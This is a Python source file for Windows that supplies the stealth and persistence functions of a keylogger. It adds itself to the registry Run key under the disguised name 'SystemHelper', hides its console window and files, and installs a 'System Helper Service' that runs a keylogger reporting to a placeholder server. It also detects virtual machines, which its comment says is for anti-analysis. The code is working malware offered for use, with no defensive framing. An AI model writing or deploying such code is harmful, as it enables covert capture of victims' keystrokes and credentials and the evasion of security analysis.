import os
import sys
import winreg
import ctypes
import subprocess

def add_to_startup():
    """Add to Windows startup via registry"""
    try:
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as reg_key:
            executable = sys.executable
            script = os.path.abspath(sys.argv[0])
            winreg.SetValueEx(reg_key, 'SystemHelper', 0, winreg.REG_SZ, f'"{executable}" "{script}"')
        return True
    except:
        return False

def hide_console():
    """Hide console window"""
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

def hide_file(filepath):
    """Set hidden attribute on file"""
    try:
        ctypes.windll.kernel32.SetFileAttributesW(filepath, 2)
    except:
        pass

def create_persistent_service():
    """Create Windows service for persistence (requires admin)"""
    try:
        import win32serviceutil
        import win32service
        import win32event
        
        class KeyloggerService(win32serviceutil.ServiceFramework):
            _svc_name_ = "SystemHelperService"
            _svc_display_name_ = "System Helper Service"
            
            def __init__(self, args):
                win32serviceutil.ServiceFramework.__init__(self, args)
                self.hWaitStop = win32event.CreateEvent(None, 0, 0, None)
            
            def SvcStop(self):
                self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
                win32event.SetEvent(self.hWaitStop)
            
            def SvcRun(self):
                # Import and run keylogger
                import keylogger
                kl = keylogger.ProfessionalKeylogger(
                    "http://your-server:5000",
                    "your-api-key"
                )
                kl.run()
        
        win32serviceutil.HandleCommandLine(KeyloggerService)
        return True
    except:
        return False

def check_virtual_machine():
    """Basic VM detection (for anti-analysis)"""
    vm_indicators = [
        "vbox", "vmware", "qemu", "virtual", "hyper-v"
    ]
    
    try:
        # Check BIOS
        import wmi
        c = wmi.WMI()
        for bios in c.Win32_BIOS():
            for indicator in vm_indicators:
                if indicator.lower() in bios.SerialNumber.lower():
                    return True
    except:
        pass
    
    return False